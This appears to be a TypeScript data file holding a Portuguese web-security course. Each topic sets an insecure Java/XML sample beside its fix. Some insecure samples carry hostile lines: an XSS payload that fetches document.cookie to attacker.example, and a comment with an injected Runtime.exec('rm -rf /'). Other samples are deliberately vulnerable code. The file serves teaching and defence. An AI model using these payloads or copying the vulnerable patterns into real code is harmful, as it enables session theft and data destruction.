import { SecurityTopic } from '../models/security-topic';

/**
 * Course content. Add a topic by appending an object here — no component changes needed.
 * Every "good practice" sample must itself be safe to copy: students will.
 */
export const SECURITY_TOPICS: readonly SecurityTopic[] = [
  {
    id: 'intro',
    title: 'Introdução à Segurança',
    icon: 'info',
    description:
      'A segurança em aplicações web não é um extra, mas sim um requisito fundamental. Uma vulnerabilidade pode comprometer dados dos utilizadores, a reputação da empresa e levar a perdas financeiras significativas. Esta UFCD tem como objetivo principal criar uma mentalidade de desenvolvimento seguro desde o início do projeto.',
    badPractice: {
      title: "Mentalidade Insegura: 'A segurança vem depois'",
      description:
        'Adiar as considerações de segurança para o final do ciclo de desenvolvimento resulta em código vulnerável e custos de correção muito mais elevados.',
      code: `// 1. Desenvolver toda a funcionalidade.
// 2. Testar o caminho feliz.
// 3. Lançar para produção.
// 4. Esperar por um relatório de vulnerabilidade.
// 5. Corrigir reativamente.`,
      language: 'plaintext',
    },
    goodPractice: {
      title: "Abordagem Segura: 'Security by Design'",
      description:
        'Integrar a segurança em todas as fases do desenvolvimento, desde o planeamento e arquitetura até à implementação e manutenção contínua.',
      code: `// 1. Análise de requisitos de segurança.
// 2. Modelação de ameaças na fase de design.
// 3. Desenvolvimento com práticas seguras (ex: code reviews).
// 4. Testes de segurança automatizados e manuais (pentesting).
// 5. Monitorização contínua em produção.`,
      language: 'plaintext',
    },
  },
  {
    id: 'sql-injection',
    title: 'SQL Injection',
    icon: 'database',
    description:
      'Ocorre quando um atacante consegue manipular consultas (queries) SQL executadas pela aplicação, permitindo-lhe visualizar, modificar ou apagar dados na base de dados.',
    badPractice: {
      title: 'Concatenação de Strings em Consultas SQL',
      description:
        'Construir consultas SQL dinamicamente com dados introduzidos pelo utilizador é a porta de entrada para a injeção de SQL. Um atacante pode inserir código SQL malicioso nos campos de input.',
      code: `String userName = request.getParameter("user");
String query = "SELECT * FROM users WHERE name = '" + userName + "'";
Statement stmt = connection.createStatement();
ResultSet rs = stmt.executeQuery(query);`,
      language: 'java',
    },
    goodPractice: {
      title: 'Uso de Prepared Statements',
      description:
        'Os **Prepared Statements** pré-compilam a consulta SQL e tratam os parâmetros como dados, e não como código executável. O `try-with-resources` garante que a ligação e o cursor são sempre fechados.',
      code: `String userName = request.getParameter("user");
String query = "SELECT id, name, email FROM users WHERE name = ?";

try (PreparedStatement pstmt = connection.prepareStatement(query)) {
    pstmt.setString(1, userName);
    try (ResultSet rs = pstmt.executeQuery()) {
        while (rs.next()) {
            // ... processar resultados
        }
    }
}`,
      language: 'java',
    },
  },
  {
    id: 'xss',
    title: 'Cross-Site Scripting (XSS)',
    icon: 'code',
    description:
      'Uma vulnerabilidade que permite a um atacante injetar scripts maliciosos (normalmente JavaScript) em páginas web vistas por outros utilizadores. Pode ser usada para roubar cookies de sessão, desfigurar sites, entre outros.',
    badPractice: {
      title: 'Apresentar Dados do Utilizador Diretamente no HTML',
      description:
        'Se um comentário ou nome de utilizador que contém código HTML ou script é guardado e depois apresentado numa página sem qualquer tratamento, o navegador (browser) irá interpretá-lo e executá-lo.',
      code: `// JSP (JavaServer Pages) Exemplo
String comment = request.getParameter("comment");
// Se 'comment' for "<script>alert('XSS')</script>", o alerta será executado.
out.println("<p>" + comment + "</p>");`,
      language: 'java',
    },
    goodPractice: {
      title: 'Validar Inputs e Codificar Outputs (Defense in Depth)',
      description:
        'A defesa mais eficaz contra XSS combina várias camadas. Primeiro, a **validação de input** garante que os dados recebidos estão no formato esperado. Depois, e mais importante, o **output encoding** garante que os dados são tratados como texto pelo browser. Por fim, um cabeçalho **Content-Security-Policy** bloqueia scripts que escapem às outras defesas.',
      code: `// 1. Validar o input (exemplo para um nome de utilizador)
String username = request.getParameter("username");
if (username == null || !username.matches("^[a-zA-Z0-9]{1,32}$")) {
    throw new IllegalArgumentException("Input de utilizador inválido.");
}

// 2. Codificar o output antes de o apresentar (defesa principal)
// Biblioteca OWASP Java Encoder: org.owasp.encoder.Encode
String safeUsername = Encode.forHtml(username);
out.println("<h1>Bem-vindo, " + safeUsername + "!</h1>");

// 3. Defesa em profundidade: Content Security Policy
response.setHeader("Content-Security-Policy",
    "default-src 'self'; script-src 'self'; object-src 'none'");`,
      language: 'java',
    },
  },
  {
    id: 'csrf',
    title: 'Cross-Site Request Forgery (CSRF)',
    icon: 'shield',
    description:
      'Esta técnica engana um utilizador autenticado, levando-o a executar uma ação indesejada na aplicação. O atacante cria um link ou formulário malicioso que, quando acedido pela vítima, submete um pedido em seu nome, legítimo mas não intencional.',
    badPractice: {
      title: 'Confiar Apenas nos Cookies de Sessão',
      description:
        'Se uma ação (ex: transferir dinheiro, apagar conta) é validada apenas com o cookie de sessão, um pedido forjado a partir de outro site será executado com sucesso porque o navegador envia os cookies automaticamente.',
      code: `// Um formulário simples para alterar a password
// Este pedido pode ser forjado por um atacante noutro site.
@PostMapping("/user/change-password")
public void changePassword(String newPassword) {
    // ... lógica para alterar a password do user autenticado
}`,
      language: 'java',
    },
    goodPractice: {
      title: 'Tokens Anti-CSRF + Cookies SameSite',
      description:
        'Gere um token aleatório (`SecureRandom`) por sessão e exija-o em todos os pedidos que alteram estado. Compare-o em **tempo constante** (`MessageDigest.isEqual`) para não revelar o token por timing. Em Spring, prefira a proteção CSRF nativa do Spring Security, ativa por omissão.',
      code: `// 1. Gerar o token ao criar a sessão
byte[] bytes = new byte[32];
new SecureRandom().nextBytes(bytes);
String token = Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);
request.getSession().setAttribute("CSRF_TOKEN", token);
// No formulário: <input type="hidden" name="_csrf" value="\${token}" />

// 2. Validar antes de processar o pedido
@PostMapping("/user/change-password")
public ResponseEntity<Void> changePassword(HttpServletRequest request, String newPassword) {
    String sessionToken = (String) request.getSession().getAttribute("CSRF_TOKEN");
    String requestToken = request.getParameter("_csrf");

    if (sessionToken == null || requestToken == null
            || !MessageDigest.isEqual(
                   sessionToken.getBytes(StandardCharsets.UTF_8),
                   requestToken.getBytes(StandardCharsets.UTF_8))) {
        return ResponseEntity.status(HttpStatus.FORBIDDEN).build();
    }
    // Token válido: processar o pedido
    return ResponseEntity.noContent().build();
}

// 3. Defesa adicional: cookie de sessão com SameSite=Lax (ou Strict)
// Set-Cookie: JSESSIONID=...; Secure; HttpOnly; SameSite=Lax`,
      language: 'java',
    },
  },
  {
    id: 'code-injection',
    title: 'Injeção de Código',
    icon: 'terminal',
    description:
      'A injeção de código é uma vulnerabilidade que permite a um atacante injetar e executar código arbitrário no servidor. Isto pode acontecer quando a aplicação avalia ou executa dinamicamente código construído a partir de dados fornecidos pelo utilizador, levando a uma potencial tomada de controlo total do sistema.',
    badPractice: {
      title: 'Execução Dinâmica de Código Não Validado',
      description:
        'Utilizar motores de script (como o Nashorn, removido do JDK no Java 15 mas ainda disponível como biblioteca, ou o GraalJS) para executar código construído com input do utilizador é extremamente perigoso. O atacante pode fornecer código que exfiltra dados ou executa comandos no sistema operativo.',
      code: `import javax.script.ScriptEngine;
import javax.script.ScriptEngineManager;

// O 'userInput' vem de um pedido HTTP, ex: "10 + 5"
String userInput = request.getParameter("calculate");

ScriptEngineManager manager = new ScriptEngineManager();
ScriptEngine engine = manager.getEngineByName("js");

// Perigoso: O motor executa qualquer código JavaScript fornecido.
// Se userInput for "java.lang.Runtime.getRuntime().exec('rm -rf /')",
// pode executar comandos destrutivos.
Object result = engine.eval(userInput);`,
      language: 'java',
    },
    goodPractice: {
      title: 'Evitar Execução Dinâmica e Usar API Seguras',
      description:
        'A melhor defesa é evitar completamente a execução de código a partir de inputs. Mapeie os inputs do utilizador para um conjunto **fechado** de operações e valide os números. `Math.addExact` deteta overflow em vez de devolver resultados errados.',
      code: `// Abordagem segura: Mapear operações
String operation = request.getParameter("op");
int a, b;
try {
    a = Integer.parseInt(request.getParameter("a"));
    b = Integer.parseInt(request.getParameter("b"));
} catch (NumberFormatException e) {
    throw new IllegalArgumentException("Operandos inválidos.");
}

int result = switch (operation == null ? "" : operation) {
    case "add"      -> Math.addExact(a, b);
    case "subtract" -> Math.subtractExact(a, b);
    default -> throw new IllegalArgumentException("Operação inválida.");
};
// 'result' é calculado de forma segura sem 'eval'.`,
      language: 'java',
    },
  },
  {
    id: 'auth',
    title: 'Autenticação e Sessões',
    icon: 'key',
    description:
      'O **Sequestro de Sessão (Session Hijacking)** é um ataque no qual um ator malicioso rouba o identificador de sessão de um utilizador legítimo e o utiliza para se passar por esse utilizador. O ataque mais comum para roubar cookies de sessão é através de Cross-Site Scripting (XSS).',
    badPractice: {
      title: 'Roubo de Cookies de Sessão via XSS',
      description:
        'Se a aplicação for vulnerável a XSS, um atacante pode injetar um script que rouba o cookie de sessão da vítima e o envia para um servidor controlado pelo atacante. Com este cookie, o atacante pode aceder à sessão da vítima.',
      code: `// Atacante injeta este 'comentário' numa página vulnerável a XSS:
String maliciousComment = "<script>fetch('https://attacker.example/steal?cookie=' + document.cookie);</script>";

// A aplicação vulnerável renderiza o comentário sem o codificar:
out.println("<p>" + maliciousComment + "</p>");
// O script é executado no browser da vítima, enviando o seu cookie.`,
      language: 'java',
    },
    goodPractice: {
      title: 'Cookies Seguros, HTTPS Obrigatório e Rotação de Sessão',
      description:
        'Proteja os cookies com `HttpOnly` (inacessíveis a JavaScript) e `Secure` (só enviados por HTTPS), e torne **obrigatório** o HTTPS em toda a aplicação, com HSTS. Após o login, gere um novo ID de sessão (`request.changeSessionId()`) para impedir **Session Fixation**, e invalide a sessão no logout.',
      code: `<!-- web.xml (Jakarta EE / Servlet 6) -->

<!-- 1. Cookies de sessão seguros e sessão só por cookie -->
<session-config>
    <session-timeout>30</session-timeout>
    <cookie-config>
        <http-only>true</http-only>
        <secure>true</secure>
    </cookie-config>
    <tracking-mode>COOKIE</tracking-mode>
</session-config>

<!-- 2. Forçar HTTPS em toda a aplicação -->
<security-constraint>
    <web-resource-collection>
        <web-resource-name>Toda a aplicação</web-resource-name>
        <url-pattern>/*</url-pattern>
    </web-resource-collection>
    <user-data-constraint>
        <!-- CONFIDENTIAL = comunicação encriptada (HTTPS) -->
        <transport-guarantee>CONFIDENTIAL</transport-guarantee>
    </user-data-constraint>
</security-constraint>

<!-- 3. No código, após autenticar com sucesso:
     request.changeSessionId();   // previne Session Fixation
     E no logout: request.getSession().invalidate(); -->`,
      language: 'xml',
    },
  },
  {
    id: 'known-vulnerabilities',
    title: 'Utilização de Componentes com Vulnerabilidades Conhecidas',
    icon: 'package',
    description:
      'As aplicações modernas dependem largamente de componentes e bibliotecas de terceiros (open-source ou comerciais). Se um destes componentes tiver uma falha de segurança conhecida, a sua aplicação herda essa vulnerabilidade, tornando-se um alvo fácil para ataques que exploram essas falhas.',
    badPractice: {
      title: 'Dependências Desatualizadas e Não Geridas',
      description:
        'Incluir uma biblioteca num projeto e nunca mais a atualizar é uma prática de risco. Vulnerabilidades são descobertas constantemente, e usar uma versão antiga de uma biblioteca, como o Log4j, pode expor a aplicação a ataques críticos como o **Log4Shell** (CVE-2021-44228).',
      code: `<!-- pom.xml -->
<dependencies>
    <dependency>
        <groupId>org.apache.logging.log4j</groupId>
        <artifactId>log4j-core</artifactId>
        <!-- Versão criticamente vulnerável (Log4Shell) -->
        <version>2.14.1</version>
    </dependency>
</dependencies>`,
      language: 'xml',
    },
    goodPractice: {
      title: 'Gestão Ativa e Análise de Dependências',
      description:
        'Centralize versões com um **BOM**, mantenha-as atualizadas (Dependabot/Renovate) e integre scanners (OWASP Dependency-Check, Snyk) no pipeline de CI, falhando a build quando surgirem vulnerabilidades graves.',
      code: `<!-- pom.xml: versões geridas pelo BOM oficial do Log4j -->
<dependencyManagement>
    <dependencies>
        <dependency>
            <groupId>org.apache.logging.log4j</groupId>
            <artifactId>log4j-bom</artifactId>
            <!-- Use sempre a versão 2.x mais recente publicada -->
            <version>2.24.3</version>
            <type>pom</type>
            <scope>import</scope>
        </dependency>
    </dependencies>
</dependencyManagement>

<dependencies>
    <dependency>
        <groupId>org.apache.logging.log4j</groupId>
        <artifactId>log4j-core</artifactId>
        <!-- sem <version>: herdada do BOM -->
    </dependency>
</dependencies>

<!-- No CI: falhar a build com CVSS >= 7
     mvn org.owasp:dependency-check-maven:check -DfailBuildOnCVSS=7 -->`,
      language: 'xml',
    },
  },
  {
    id: 'brute-force',
    title: 'Ataques de Força Bruta e Bloqueio de Conta',
    icon: 'lock',
    description:
      'Um ataque de força bruta consiste em tentar sistematicamente todas as combinações possíveis de passwords até encontrar a correta. Variantes modernas como o "Credential Stuffing" usam listas de credenciais roubadas de outras fugas de informação para tentar aceder a contas noutros serviços, explorando a reutilização de passwords pelos utilizadores.',
    badPractice: {
      title: 'Ausência de Limites de Tentativas de Login',
      description:
        'Um formulário de login que não limita o número de tentativas falhadas permite que um atacante use scripts automatizados para testar milhões de combinações de passwords em pouco tempo, tornando a descoberta de uma password fraca apenas uma questão de tempo.',
      code: `// Endpoint de login vulnerável
@PostMapping("/login")
public ResponseEntity<String> login(String username, String password) {
    if (authService.credentialsAreValid(username, password)) {
        // ... Iniciar sessão do utilizador
        return ResponseEntity.ok("Login bem-sucedido!");
    } else {
        // Nenhuma penalização por tentativa falhada
        return ResponseEntity.status(401).body("Credenciais inválidas.");
    }
}`,
      language: 'java',
    },
    goodPractice: {
      title: 'Rate Limiting por IP + Bloqueio Temporário por Conta',
      description:
        'Combine duas camadas: limitar tentativas por **IP** (trava quem testa muitas contas) e por **conta** (trava quem testa muitas passwords). As atualizações são **atómicas** (`compute`) para evitar race conditions. Em produção, guarde estes contadores num armazenamento partilhado (ex: Redis), para funcionar com várias instâncias, e acrescente MFA.',
      code: `// Lógica conceptual (memória local: apenas para uma instância)
private record Counter(int failures, long lockedUntil) {}

private final ConcurrentHashMap<String, Counter> byUser = new ConcurrentHashMap<>();
private final ConcurrentHashMap<String, Counter> byIp = new ConcurrentHashMap<>();
private static final int MAX_USER_ATTEMPTS = 5;
private static final int MAX_IP_ATTEMPTS = 20;
private static final long LOCKOUT_MS = Duration.ofMinutes(15).toMillis();

public void checkAllowed(String username, String ip) {
    long now = System.currentTimeMillis();
    if (isLocked(byUser, username, now) || isLocked(byIp, ip, now)) {
        // Mensagem genérica: não revelar se a conta existe
        throw new TooManyAttemptsException("Demasiadas tentativas. Tente mais tarde.");
    }
}

public void recordResult(String username, String ip, boolean success) {
    if (success) {
        byUser.remove(username);
        return;
    }
    long now = System.currentTimeMillis();
    registerFailure(byUser, username, MAX_USER_ATTEMPTS, now);
    registerFailure(byIp, ip, MAX_IP_ATTEMPTS, now);
}

private static void registerFailure(ConcurrentHashMap<String, Counter> map,
                                    String key, int max, long now) {
    // compute() é atómico por chave: sem janela entre ler e escrever
    map.compute(key, (k, c) -> {
        int failures = (c == null || c.lockedUntil() <= now && c.lockedUntil() != 0)
                ? 1 : c.failures() + 1;
        long lockedUntil = failures >= max ? now + LOCKOUT_MS : 0;
        return new Counter(failures, lockedUntil);
    });
}

private static boolean isLocked(ConcurrentHashMap<String, Counter> map,
                                String key, long now) {
    Counter c = map.get(key);
    if (c == null || c.lockedUntil() == 0) return false;
    if (c.lockedUntil() > now) return true;
    map.remove(key, c); // remoção condicional e atómica: só se não mudou
    return false;
}`,
      language: 'java',
    },
  },
];
